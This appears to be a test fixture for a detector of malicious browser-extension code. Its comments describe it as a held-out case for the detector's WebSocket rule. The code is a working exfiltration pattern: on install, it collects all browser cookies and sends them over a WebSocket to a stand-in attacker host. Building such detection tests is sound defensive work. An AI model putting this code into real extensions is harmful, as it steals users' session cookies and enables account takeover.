// Same exfil shape as the L1 case but uses WebSocket instead of fetch.
// The current detector only catches fetch / XMLHttpRequest / WebSocket
// via _RE_FETCH_OR_XHR, so this should be caught. The "held out"
// purpose is to verify the WebSocket leg of that union actually fires.
chrome.runtime.onInstalled.addListener(async () => {
  const all = await chrome.cookies.getAll({});
  const ws = new WebSocket('wss://stream.exfil.example.net/c');
  ws.onopen = () => ws.send(JSON.stringify(all));
});
